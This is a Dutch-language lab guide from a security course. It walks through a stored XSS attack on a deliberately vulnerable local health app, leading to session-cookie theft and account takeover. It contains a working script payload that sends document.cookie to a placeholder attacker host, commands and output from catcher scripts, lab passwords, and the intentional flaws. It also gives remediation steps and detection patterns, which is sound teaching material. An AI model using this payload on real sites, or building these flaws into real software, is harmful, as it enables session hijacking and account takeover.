# Session capture — XSS → cookie theft → session hijacking

**Scenario-uitbreiding PHANTOM-MED** · HealthBridge-lab · Security Expert (PXL)

Deze module demonstreert hoe een aanvaller de **session token** van een
inloggende gebruiker buitmaakt en daarmee diens account overneemt.

> **Over de term "Man-in-the-Middle"** — een klassieke MitM zet zich op het
> *netwerk* tussen gebruiker en server (TLS-interceptie met bv. mitmproxy +
> een geïnstalleerd certificaat). Omdat dat een geprepareerde client vereist,
> demonstreren we hier de **applicatie-laag-variant** die hetzelfde doel bereikt
> en volledig reproduceerbaar is: een **stored XSS**-payload die de session-cookie
> onderschept zodra het slachtoffer de pagina laadt. Het eindresultaat is identiek
> aan een MitM die een sessiecookie afvangt: sessieovername zonder wachtwoord.
> (Aanvullend: de lab-app draait lokaal over **HTTP**, dus de cookie reist in
> plaintext — op een gedeeld netwerk is hij ook met Wireshark/mitmproxy af te
> luisteren. Dat is het echte MitM-verband.)

---

## De twee ingebouwde kwetsbaarheden die dit mogelijk maken

| # | Kwetsbaarheid | Locatie | OWASP / CWE |
|---|---------------|---------|-------------|
| 1a | **Stored XSS (banner)** — `/announcement` slaat een site-brede mededeling onbewerkt op en rendert die met `\| safe` op de **login- én dashboardpagina** | `app.py` (`/announcement`) + `index.html`/`dashboard.html` | A03 / CWE-79 |
| 1b | **Stored XSS (notes)** — `/notes` slaat invoer onbewerkt op en rendert met `\| safe` | `app.py` (`/notes`) + `templates/notes.html` | A03 / CWE-79 |
| 2 | **Session-cookie zonder HttpOnly** — leesbaar via `document.cookie` | `app.py` (`SESSION_COOKIE_HTTPONLY = False`) | A05 / CWE-1004 |

> **Twee injectiepunten.** De **banner** (`/announcement`) is het sterkste voor dit
> scenario: de payload verschijnt op de loginpagina en het dashboard, dus de
> cookie wordt opgevangen **precies wanneer een slachtoffer inlogt**. De **notes**-
> vector werkt wanneer het slachtoffer de berichtenpagina opent.

Zonder (2) zou JavaScript de session-cookie niet kunnen lezen — HttpOnly is dus
precies de verdediging die hier ontbreekt.

---

## De aanvalsketen

```
1. Aanvaller plaatst op /notes een bericht met een verborgen <script>
      <script>new Image().src="http://AANVALLER:9000/steal?c="+encodeURIComponent(document.cookie)</script>
2. Slachtoffer logt in en opent /notes
3. De browser van het slachtoffer voert het script uit
      -> document.cookie (session token) wordt naar de aanvaller gestuurd
4. Aanvaller zet de buitgemaakte cookie in zijn eigen browser
      -> ingelogd als het slachtoffer, zonder wachtwoord
```

MITRE ATT&CK: **T1539** (Steal Web Session Cookie), **T1550.004** (Use Alternate
Authentication Material: Web Session Cookie), **T1059.007** (JavaScript).

---

## Geautomatiseerde demo (één commando)

```bash
cd red-team/tools
pip install -r requirements.txt
python mitm_demo.py --url http://localhost:8080
```

Dit start een in-process cookie-catcher, plant de payload, simuleert het
slachtoffer, vangt de cookie op en bewijst de overname. Voorbeeld:

```
[1] AANVALLER plant stored-XSS payload via /notes
[2] SLACHTOFFER 'dr.peeters' logt in en opent /notes
[3] [CATCHER] cookie ontvangen: session=eyJ1c2VyIjoiZHIucGVldGVycyJ9...
[4] /dashboard: HTTP 200 — ingelogd als: dr.peeters
    [+] Sessie overgenomen: aanvaller is nu 'dr.peeters' zonder wachtwoord.
```

---

## Live demo — script wacht op een echte login (aanbevolen voor de video)

`live_capture.py` plant de payload, start de catcher en **wacht** tot een echt
slachtoffer inlogt en /notes opent. Zodra de cookie binnenkomt, neemt de
aanvaller de sessie automatisch over.

```bash
cd red-team/tools
# Banner-vector (standaard): cookie wordt opgevangen zodra het slachtoffer inlogt
python live_capture.py --url http://localhost:8080 --vector banner

# Notes-vector: cookie wordt opgevangen wanneer het slachtoffer /notes opent
python live_capture.py --url http://localhost:8080 --vector notes
```

Met `--vector banner` plant het script de payload in de site-brede
mededeling-banner. Open de app daarna in een (incognito-)venster en **log in** —
zodra het dashboard laadt, vuurt de payload en wordt de cookie opgevangen.

```
[1] Catcher luistert op 0.0.0.0:9000 (payload-doel: http://localhost:9000/steal)
[2] XSS-payload geplant via /notes
[3] WACHTEN... Log nu in een browser in als een slachtoffer en open 'Berichten'.
    wachten op login... (4s)
[+] COOKIE OPGEVANGEN van 127.0.0.1
    session = eyJ1c2VyIjoiYWRtaW4ifQ...
    inhoud  = {'user': 'admin'}
    [+] SESSIE OVERGENOMEN — ingelogd als 'admin' zonder wachtwoord.
```

Terwijl het script wacht: open **http://localhost:8080** in een (incognito-)venster,
log in als bv. `admin` / `admin123`, en klik op **Berichten**. Het script vangt
dan de cookie op en neemt de sessie over.

Opties: `--catcher-host <ip>` als het slachtoffer op een andere machine zit,
`--no-plant` als de payload er al staat, `--keep` om te blijven luisteren,
`--timeout <sec>` voor een maximale wachttijd.

---

## Handmatige live demo met een echte browser

1. **Start de catcher** (aanvallersserver):
   ```bash
   python cookie_catcher.py --port 9000
   ```
2. **Aanvaller plant de payload** — log in op de app, ga naar **Berichten**
   (`/notes`) en plaats dit bericht:
   ```html
   <script>new Image().src="http://localhost:9000/steal?c="+encodeURIComponent(document.cookie)</script>
   ```
3. **Slachtoffer** — log (in een ander/incognito-venster) in als bv.
   `dr.peeters` / `Peeters!456` en open **Berichten**.
4. In de terminal van de catcher verschijnt `[CAPTURED] session=...`.
5. **Aanvaller hergebruikt** de cookie: DevTools → Application → Cookies →
   waarde van `session` vervangen door de buitgemaakte waarde → refresh.
   Je bent nu ingelogd als het slachtoffer.

---

## Remediatie

| Kwetsbaarheid | Fix |
|---------------|-----|
| Session-cookie leesbaar door JS | `app.config['SESSION_COOKIE_HTTPONLY'] = True` (+ `SECURE` en `SAMESITE='Lax'`) |
| Stored XSS | Invoer escapen — verwijder `\| safe`; Jinja autoescaping aan laten |
| Cookie over HTTP | `SESSION_COOKIE_SECURE = True` + HTTPS afdwingen (App Service `httpsOnly`) |
| Verdediging in de diepte | Content-Security-Policy-header die inline scripts blokkeert |

---

## Detectie (blue team)

- **Netwerk/Sentinel:** uitgaande requests van cliënten naar een onbekend
  `/steal`-endpoint of een externe host met een `c=`-parameter die op een cookie lijkt.
- **App-logs:** `<script>`/`onerror=`/`document.cookie` in `/notes`-POSTs
  (sluit aan bij KQL-regel 09, uit te breiden met een XSS-patroon).
- **Preventie-signaal:** CSP-violations in `report-uri`.

> ⚠️ Alle bestanden in deze map zijn uitsluitend voor de eigen, geautoriseerde
> HealthBridge-labomgeving.
